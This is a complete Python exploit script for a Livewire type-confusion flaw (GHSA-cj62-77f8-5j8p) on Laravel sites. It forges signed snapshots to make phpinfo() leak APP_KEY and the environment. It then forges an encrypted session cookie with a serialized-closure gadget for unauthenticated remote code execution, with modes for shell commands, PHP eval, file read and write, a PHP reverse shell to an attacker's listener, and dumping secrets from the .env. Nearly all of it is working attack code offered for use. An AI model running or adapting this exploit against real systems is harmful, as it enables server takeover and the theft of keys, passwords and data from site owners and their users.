#!/usr/bin/env python3
# Exploit Title: Laravel Livewire 4.3.2-4.4.13 - Snapshot Type Confusion APP_KEY Disclosure / RCE
# Date: 2026-12-30
# Exploit Author: Joshua van der Poll (HackIndex)
# Vendor Homepage: https://livewire.laravel.com
# Software Link: https://github.com/livewire/livewire
# Version: Livewire >= 4.3.2, < 4.4.14 (fixed in 4.4.14), on Laravel 10 through 13
# Tested on: Linux (Docker, PHP 8.3)
# CVE: GHSA-cj62-77f8-5j8p
#
# What: unauthenticated APP_KEY disclosure over HTTP, with optional escalation to command execution
# Impact: any public WithPagination component leaks APP_KEY via phpinfo; on cookie-session apps
#         the key is forged into a signed session cookie for unauthenticated RCE
# Scope: HTTP only, one target; RCE modes need SESSION_DRIVER=cookie and the openssl binary
# Credit: vulnerability reported by kryzi and vicevirus (livewire advisory)
# Repo: https://github.com/joshuavanderpoll/GHSA-cj62-77f8-5j8p
import argparse
import base64
import hashlib
import hmac
import html
import http.cookiejar
import json
import os
import re
import secrets
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

USER_AGENT = (
    "Mozilla/5.0 AppleWebKit/537.36 "
    "(GHSA-cj62-77f8-5j8p; +https://github.com/joshuavanderpoll/GHSA-cj62-77f8-5j8p)"
)


def session(insecure):
    handlers = [urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())]
    if insecure:
        handlers.append(
            urllib.request.HTTPSHandler(context=ssl._create_unverified_context())
        )
    return urllib.request.build_opener(*handlers)


def fetch(opener, url, timeout):
    request = urllib.request.Request(url, headers={"User-Agent": USER_AGENT})
    try:
        with opener.open(request, timeout=timeout) as answer:
            return answer.status, answer.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as answer:
        return answer.code, answer.read().decode("utf-8", "replace")


def send(opener, url, body, content_type, token, referer, timeout):
    request = urllib.request.Request(url, data=body, method="POST")
    request.add_header("Content-Type", content_type)
    request.add_header("X-Livewire", "true")
    request.add_header("Accept", "application/json")
    request.add_header("User-Agent", USER_AGENT)
    if token:
        request.add_header("X-CSRF-TOKEN", token)
    if referer:
        request.add_header("Referer", referer)
    try:
        with opener.open(request, timeout=timeout) as answer:
            return answer.status, answer.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as answer:
        return answer.code, answer.read().decode("utf-8", "replace")


def snapshot_in(text):
    try:
        state = json.loads(text)["components"][0]["snapshot"]
        return state if isinstance(state, str) else None
    except (ValueError, KeyError, IndexError, TypeError):
        return None


def find_component(opener, base, path, timeout, report=None):
    # first page carrying a WithPagination component, with its update endpoint and CSRF token
    # with no --path, follow same-host links from the home page too
    home = base + (path or "/")
    if report:
        report("@", "locating a WithPagination component")
    status, text = fetch(opener, home, timeout)
    candidates = (
        [None]
        if path
        else [None] + re.findall(r'<a\b[^>]*?\bhref="([^"#]+)', text, re.I)
    )
    host = urllib.parse.urlsplit(base).netloc
    seen = {home}
    for link in candidates:
        if link is not None:
            url = urllib.parse.urljoin(base + "/", html.unescape(link))
            if (
                url in seen
                or len(seen) > 25
                or urllib.parse.urlsplit(url).netloc != host
            ):
                continue
            seen.add(url)
            status, text = fetch(opener, url, timeout)
        if status != 200:
            continue
        endpoint = re.search(r'data-update-uri="([^"]+)"', text) or re.search(
            r"(livewire-[a-f0-9]+)/livewire", text
        )
        if not endpoint:
            continue
        uri = (
            endpoint.group(1)
            if endpoint.re.pattern.startswith("data")
            else "/" + endpoint.group(1) + "/update"
        )
        token = re.search(r'data-csrf="([^"]*)"', text) or re.search(
            r'csrf="([^"]+)"', text
        )
        for found in re.findall(r'wire:snapshot="([^"]+)"', text):
            state = html.unescape(found)
            if '"paginators"' in state:
                resolved = urllib.parse.urljoin(base + "/", html.unescape(uri))
                csrf = html.unescape(token.group(1)) if token else ""
                if report:
                    report("+", "component found", home if link is None else url)
                    report("*", "update endpoint", resolved)
                    if csrf:
                        report("*", "CSRF token", csrf)
                return state, resolved, csrf
    return None


def leak_phpinfo(base, path=None, timeout=10.0, insecure=False, report=None):
    # run the chain against one target, return the phpinfo() HTML or None if not vulnerable
    # name/key is a paginator entry of our own, so the app's pages stay untouched
    name, key, cls = "hx", "leak", "Illuminate\\Support\\LazyCollection"
    opener = session(insecure)
    found = find_component(opener, base, path, timeout, report)
    if not found:
        return None
    state, endpoint, token = found

    # Settle the signed state with one ordinary update.
    status, text = send(
        opener,
        endpoint,
        json.dumps(
            {
                "_token": token,
                "components": [{"snapshot": state, "updates": {}, "calls": []}],
            }
        ).encode(),
        "application/json",
        token,
        "",
        timeout,
    )
    state = snapshot_in(text) or state

    # smuggle an uploaded file past Livewire as JSON, then sign our Referer type tag onto it
    call = "components[0][calls][%d][%s]"
    query = urllib.parse.urlencode(
        [
            ("components[0][snapshot]", state),
            ("components[0][updates][paginators.%s]" % name, "1"),
            (call % (0, "method"), "setPage"),
            (call % (0, "params") + "[pageName]", name),
            (call % (1, "method"), "getPage"),
            (call % (1, "params") + "[0]", name + "." + key),
        ]
    )
    tag = urllib.parse.urlencode(
        [
            ("%s[%s][0]" % (name, key), ""),
            ("%s[%s][1][s]" % (name, key), "elcln"),
            ("%s[%s][1][class]" % (name, key), cls),
            ("%s[%s][1][modelClass]" % (name, key), ""),
        ]
    )
    boundary = "hx/json"
    body = (
        '--%s\r\nContent-Disposition: form-data; name="%s"; filename="page.txt"\r\n'
        "Content-Type: text/plain\r\n\r\npage\r\n--%s--\r\n"
        % (boundary, call % (0, "params") + "[page]", boundary)
    ).encode()
    status, text = send(
        opener,
        endpoint + "?" + query,
        body,
        'multipart/form-data; boundary="%s"' % boundary,
        token,
        base + "/?" + tag,
        timeout,
    )
    signed = snapshot_in(text)
    if status == 404 or not signed:
        return None
    if report:
        report("+", "server signed our attacker-controlled type (elcln:LazyCollection)")

    # build LazyCollection, point its source at phpinfo, return it so JSON encoding calls it
    calls = [
        {"method": "getPage", "params": ["%s.%s.source" % (name, key)]},
        {"method": "getPage", "params": [name]},
        {"method": "setPage", "params": [1, name]},
    ]
    referer = (
        base
        + "/?"
        + urllib.parse.urlencode([("%s[%s][source]" % (name, key), "phpinfo")])
    )
    status, text = send(
        opener,
        endpoint,
        json.dumps(
            {
                "_token": token,
                "components": [
                    {
                        "snapshot": signed,
                        "updates": {"paginators.%s.%s" % (name, key): []},
                        "calls": calls,
                    }
                ],
            }
        ).encode(),
        "application/json",
        token,
        referer,
        timeout,
    )

    if not (
        re.search(r"<title>[^<]*phpinfo\(\)</title>", text) and "PHP Version" in text
    ):
        return None
    if report:
        report("+", "phpinfo() reflected, environment exposed")
    return text


def info_rows(info):
    rows = []
    for row in re.findall(r"<tr[^>]*>(.*?)</tr>", info, re.S):
        cells = [
            html.unescape(re.sub(r"<[^>]+>", "", cell)).strip()
            for cell in re.findall(r"<td[^>]*>(.*?)</td>", row, re.S)
        ]
        if cells:
            rows.append(cells)
    return rows


def info_value(rows, name):
    for cells in rows:
        if cells[0] == name:
            return cells[1] if len(cells) > 1 else ""
    return None


def extract_app_key(info):
    row = info_value(info_rows(info), "$_ENV['APP_KEY']") or info_value(
        info_rows(info), "$_SERVER['APP_KEY']"
    )
    if row:
        return row.strip()
    match = re.search(r"\bAPP_KEY\b\D{0,40}(base64:[A-Za-z0-9+/=]{30,})", info)
    return match.group(1).strip() if match else None


def php_fingerprint(info):
    # high-value facts: where the app lives, which PHP and OS, whether exec is allowed
    rows = info_rows(info)
    version = re.search(r"PHP Version ([^\s<]+)", info)
    extension_dir = info_value(rows, "extension_dir")
    php_binary = (
        extension_dir.split("/lib/php")[0] + "/bin/php" if extension_dir else None
    )
    fields = [
        (
            "PHP version",
            version.group(1) if version else info_value(rows, "PHP Version"),
        ),
        ("OS", info_value(rows, "System")),
        ("Document root", info_value(rows, "$_SERVER['DOCUMENT_ROOT']")),
        ("PHP binary", php_binary),
        ("disable_functions", info_value(rows, "disable_functions")),
        ("open_basedir", info_value(rows, "open_basedir")),
        ("allow_url_fopen", info_value(rows, "allow_url_fopen")),
    ]
    extensions = re.findall(r'name="module_[^"]*"[^>]*>([^<]+)</a>', info)
    return [
        (label, value) for label, value in fields if value and value != "no value"
    ], extensions


def environment(info):
    # the process env, which on a non-config-cached Laravel app is the whole .env
    env = {}
    for cells in info_rows(info):
        match = re.fullmatch(r"\$_ENV\['([^']+)'\]", cells[0])
        if match and len(cells) > 1 and cells[1] != "no value":
            env[match.group(1)] = cells[1]
    return env


def laravel_encrypt(key, plaintext):
    # Encrypter::encrypt(value, serialize=false) for AES-256-CBC, forgeable once the key is known
    iv = secrets.token_bytes(16)
    result = subprocess.run(
        ["openssl", "enc", "-aes-256-cbc", "-K", key.hex(), "-iv", iv.hex(), "-nosalt"],
        input=plaintext,
        capture_output=True,
    )
    if result.returncode:
        raise RuntimeError(
            "openssl failed: " + result.stderr.decode("utf-8", "replace")
        )
    iv_b64 = base64.b64encode(iv).decode()
    value_b64 = base64.b64encode(result.stdout).decode()
    mac = hmac.new(key, (iv_b64 + value_b64).encode(), hashlib.sha256).hexdigest()
    payload = json.dumps(
        {"iv": iv_b64, "value": value_b64, "mac": mac, "tag": ""}, separators=(",", ":")
    )
    return base64.b64encode(payload.encode()).decode()


def cookie_value_prefix(name, key):
    # EncryptCookies prepends this per-cookie HMAC prefix and validates it on read.
    return hmac.new(key, (name + "v2").encode(), hashlib.sha1).hexdigest() + "|"


def native_gadget(php):
    # the Native serializer evaluates its function string on unserialize, like phpggc Laravel/RCE
    code = (
        "eval(base64_decode('%s'));"
        % base64.b64encode((php + "exit;").encode()).decode()
    )
    return (
        'O:46:"Laravel\\SerializableClosure\\Serializers\\Native":2:'
        '{s:3:"use";b:0;s:8:"function";s:%d:"%s";}' % (len(code), code)
    )


def session_cookie_name(base, timeout, insecure, report=None):
    # read the session cookie name from Set-Cookie, XSRF-TOKEN is the other one
    jar = http.cookiejar.CookieJar()
    handlers = [urllib.request.HTTPCookieProcessor(jar)]
    if insecure:
        handlers.append(
            urllib.request.HTTPSHandler(context=ssl._create_unverified_context())
        )
    opener = urllib.request.build_opener(*handlers)
    fetch(opener, base + "/", timeout)
    names = [c.name for c in jar if c.name != "XSRF-TOKEN"]
    name = names[0] if names else "laravel-session"
    if report:
        report("*", "session cookie name", name)
    return name


def b64(text):
    return base64.b64encode(text.encode()).decode()


def payload_command(command):
    # run the command as code, with stderr folded in
    return "$OUT = shell_exec(base64_decode('%s') . ' 2>&1');" % b64(command)


def payload_code(code):
    # evaluate raw PHP and capture whatever it prints
    return "ob_start(); eval(base64_decode('%s')); $OUT = ob_get_clean();" % b64(code)


def payload_read(path):
    return "$OUT = @file_get_contents(base64_decode('%s'));" % b64(path)


def payload_write(content, path):
    return (
        "$n = @file_put_contents(base64_decode('%s'), base64_decode('%s'));"
        " $OUT = $n === false ? 'write failed' : ('wrote ' . $n . ' bytes to ' . base64_decode('%s'));"
        % (b64(path), b64(content), b64(path))
    )


def payload_shell(lhost, lport):
    return (
        "$s=@fsockopen(base64_decode('%s'),%d);"
        "if($s){while(!feof($s)){"
        "fwrite($s,'$ ');"
        "$c=trim(fgets($s));"
        "if($c==='exit')break;"
        "$o=shell_exec($c.' 2>&1');"
        "fwrite($s,$o);"
        "}fclose($s);}"
    ) % (b64(lhost), lport)


def run_payload(
    base,
    app_key,
    php_body,
    cookie_name,
    timeout,
    insecure,
    force=False,
    fire_only=False,
):
    if "base64:" not in app_key:
        return None
    key = base64.b64decode(app_key.split("base64:", 1)[1])
    opener = session(insecure)
    if fire_only:
        php = php_body + "exit;"
    else:
        marker = "hx" + secrets.token_hex(8)
        php = (
            php_body
            + "@file_put_contents(public_path(%r), isset($OUT) ? $OUT : '');"
            % (marker + ".txt")
        )
    blob = native_gadget(php)
    sid = secrets.token_hex(20)
    data = json.dumps({"data": blob, "expires": int(time.time()) + 86400})
    cookie = "%s=%s; %s=%s" % (
        cookie_name,
        laravel_encrypt(key, (cookie_value_prefix(cookie_name, key) + sid).encode()),
        sid,
        laravel_encrypt(key, (cookie_value_prefix(sid, key) + data).encode()),
    )
    request = urllib.request.Request(
        base + "/", headers={"Cookie": cookie, "User-Agent": USER_AGENT}
    )
    try:
        opener.open(request, timeout=3 if fire_only else timeout).read()
    except (urllib.error.HTTPError, urllib.error.URLError, OSError):
        pass
    if fire_only:
        return ""
    status, text = fetch(opener, base + "/" + marker + ".txt", timeout)
    return text if (status == 200 or force) else None


def paint():
    # ANSI colorizer, off when not a terminal, piped, NO_COLOR set, or --json.
    codes = {
        "grey": "90",
        "red": "31",
        "cyan": "36",
        "green": "32",
        "yellow": "33",
        "pink": "95",
        "bold": "1",
        "dim": "2",
    }
    if not sys.stdout.isatty() or os.environ.get("NO_COLOR"):
        return lambda text, *names: text
    return lambda text, *names: "\033[%sm%s\033[0m" % (
        ";".join(codes[n] for n in names),
        text,
    )


BANNER = r"""   ___ _  _ ___   _          _  __ ___   ____ ____ __ ___     ___  _ ___
  / __| || / __| /_\ ___ __ (_)/ /|_  )_|__  |__  / _( _ )___| __|(_| _ )_ __
 | (_ | __ \__ \/ _ \___/ _|| / _ \/ /___|/ /  / /  _/ _ \___|__ \| / _ \ '_ \
  \___|_||_|___/_/ \_\  \__|/ \___/___|  /_/  /_/|_| \___/   |___// \___/ .__/
                          |__/                                  |__/    |_|   """

REPO = "https://github.com/joshuavanderpoll/GHSA-cj62-77f8-5j8p"


def banner(color):
    print(color(BANNER, "pink", "bold"))
    print()
    print(
        color(
            "Laravel Livewire <= 4.4.13 | Snapshot type confusion -> APP_KEY / RCE | GHSA-cj62-77f8-5j8p",
            "dim",
        )
    )
    print(color(REPO, "dim", "bold"))
    print()


def footer(color):
    print()
    print(
        color("\u2b50 If this tool helped you, consider starring the repo: ", "yellow")
        + color(REPO, "yellow", "bold")
    )


def make_report(color):
    # print findings as the exploit uncovers them, values highlighted
    def report(prefix, label, value=None):
        line = "[%s] %s" % (prefix, label)
        if value is not None:
            line += ": " + color(value, "yellow", "bold")
        print(line)

    return report


def main():
    global USER_AGENT
    parser = argparse.ArgumentParser(
        description="GHSA-cj62-77f8-5j8p: unauthenticated APP_KEY disclosure in Livewire 4.3.2-4.4.13."
    )
    parser.add_argument("url", help="target, e.g. https://app.example.com")
    parser.add_argument(
        "--path",
        help="page that shows the pagination, if the home page does not link to it",
    )
    parser.add_argument(
        "--check",
        action="store_true",
        help="non-breaking check only: disclose the key but do not exploit further",
    )
    parser.add_argument(
        "--command",
        "-c",
        metavar="CMD",
        help="run CMD on a cookie-session target (needs openssl)",
    )
    parser.add_argument(
        "--code",
        metavar="PHP",
        help="evaluate raw PHP code on a cookie-session target (needs openssl)",
    )
    parser.add_argument(
        "--read-file",
        "-r",
        metavar="PATH",
        help="read a file on a cookie-session target (needs openssl)",
    )
    parser.add_argument(
        "--write-file",
        "-w",
        nargs=2,
        metavar=("CONTENT", "PATH"),
        help="write CONTENT to PATH on a cookie-session target (needs openssl)",
    )
    parser.add_argument(
        "--shell",
        action="store_true",
        help="send a PHP reverse shell (requires --lhost and --lport, needs openssl)",
    )
    parser.add_argument("--lhost", metavar="HOST", help="listener host for --shell")
    parser.add_argument(
        "--lport", type=int, metavar="PORT", help="listener port for --shell"
    )
    parser.add_argument(
        "--force",
        action="store_true",
        help="skip status-code checks when reading back payload output",
    )
    parser.add_argument(
        "--cookie-name",
        metavar="NAME",
        help="session cookie name (default: auto-detect, else laravel-session)",
    )
    parser.add_argument(
        "--dump-env",
        action="store_true",
        help="also dump the whole process environment from phpinfo (the .env: DB, mail, API keys)",
    )
    parser.add_argument("--json", action="store_true", help="print the result as JSON")
    parser.add_argument(
        "--timeout",
        "-timeout",
        type=float,
        default=10.0,
        metavar="S",
        help="seconds to wait for a reply (10)",
    )
    parser.add_argument(
        "--user-agent",
        "-useragent",
        default=USER_AGENT,
        metavar="UA",
        help="User-Agent header to send",
    )
    parser.add_argument(
        "--insecure", action="store_true", help="accept any TLS certificate"
    )
    args = parser.parse_args()
    USER_AGENT = args.user_agent

    if args.shell and (not args.lhost or not args.lport):
        parser.error("--shell requires --lhost and --lport")

    color = paint()
    if not args.json:
        banner(color)

    report = None if args.json else make_report(color)
    base = (args.url if "://" in args.url else "http://" + args.url).rstrip("/")
    path = args.path and "/" + args.path.lstrip("/")
    try:
        info = leak_phpinfo(base, path, args.timeout, args.insecure, report)
    except (urllib.error.URLError, OSError) as error:
        message = f"no answer: {getattr(error, 'reason', error)}"
        print(
            (
                json.dumps({"target": base, "vulnerable": None, "reason": message})
                if args.json
                else f"[-] {message}"
            ),
            file=sys.stderr,
        )
        return 2

    key = extract_app_key(info) if info else None
    fields, extensions = php_fingerprint(info) if info else ([], [])
    env = environment(info) if info else {}

    exec_mode = None
    exec_label = None
    php_body = None
    fire_only = False
    if not args.check:
        if args.command:
            exec_mode = "command"
            exec_label = args.command
            php_body = payload_command(args.command)
        elif args.code:
            exec_mode = "code"
            exec_label = args.code
            php_body = payload_code(args.code)
        elif args.read_file:
            exec_mode = "read-file"
            exec_label = args.read_file
            php_body = payload_read(args.read_file)
        elif args.write_file:
            exec_mode = "write-file"
            exec_label = "%s -> %s" % (args.write_file[0], args.write_file[1])
            php_body = payload_write(args.write_file[0], args.write_file[1])
        elif args.shell:
            exec_mode = "shell"
            exec_label = "%s:%d" % (args.lhost, args.lport)
            php_body = payload_shell(args.lhost, args.lport)
            fire_only = True

    output = None
    if key and php_body:
        try:
            cookie_name = args.cookie_name or session_cookie_name(
                base, args.timeout, args.insecure, report
            )
            output = run_payload(
                base,
                key,
                php_body,
                cookie_name,
                args.timeout,
                args.insecure,
                args.force,
                fire_only,
            )
        except (urllib.error.URLError, OSError, RuntimeError):
            output = None

    if args.json:
        result = {"target": base, "vulnerable": info is not None, "app_key": key}
        if info is not None:
            result["php"] = dict(fields)
            result["extensions"] = extensions
        if exec_mode:
            result["exec_mode"] = exec_mode
            result["exec_output"] = output
        if args.dump_env:
            result["environment"] = env
        print(json.dumps(result, indent=2))
        return 0 if info is not None else 1

    if info is None:
        print(
            "[-] "
            + base
            + ": "
            + color("not vulnerable", "green")
            + ", or no WithPagination component found (try --path)"
        )
        return 1

    print("[+] " + base + " is " + color("VULNERABLE", "red", "bold"))
    if key:
        print("[+] APP_KEY disclosed over HTTP: " + color(key, "yellow"))
    else:
        print("[+] phpinfo() ran, but APP_KEY was not in it (config cached?)")

    if fields:
        width = max(len(label) for label, _ in fields + [("extensions", "")])
        print("[*] PHP / host fingerprint:")
        for label, value in fields:
            print("      " + color(label.ljust(width), "grey") + " : " + value)
        if extensions:
            print(
                "      "
                + color("extensions".ljust(width), "grey")
                + " : "
                + color("(%d) " % len(extensions), "grey")
                + ", ".join(extensions)
            )

    if exec_mode == "shell" and output is not None:
        print(
            "[+] reverse shell payload sent to %s, check your listener on %s"
            % (color(base, "cyan"), color(exec_label, "yellow", "bold"))
        )
    elif exec_mode and output is not None:
        print(
            "[+] %s executed over HTTP (%s):" % (exec_mode, color(exec_label, "cyan"))
        )
        for line in output.rstrip("\n").splitlines():
            print("    " + color("\u2503 ", "grey") + color(line, "green", "bold"))
    elif exec_mode:
        print(
            "[-] %s did not run: target is not using cookie sessions, or the"
            % exec_mode
        )
        print(
            "    session cookie name is wrong (try --cookie-name). The key is still disclosed."
        )

    if args.dump_env:
        secret = re.compile(r"PASS|SECRET|KEY|TOKEN|CRED|SALT|DSN|AUTH|PRIVATE", re.I)
        print("[*] environment (%d values):" % len(env))
        width = max((len(name) for name in env), default=0)
        for name in sorted(env):
            value = color(env[name], "yellow" if secret.search(name) else "green")
            print(
                "      "
                + color(name.ljust(width), "cyan")
                + color(" = ", "grey")
                + value
            )

    footer(color)
    return 0


if __name__ == "__main__":
    sys.exit(main())
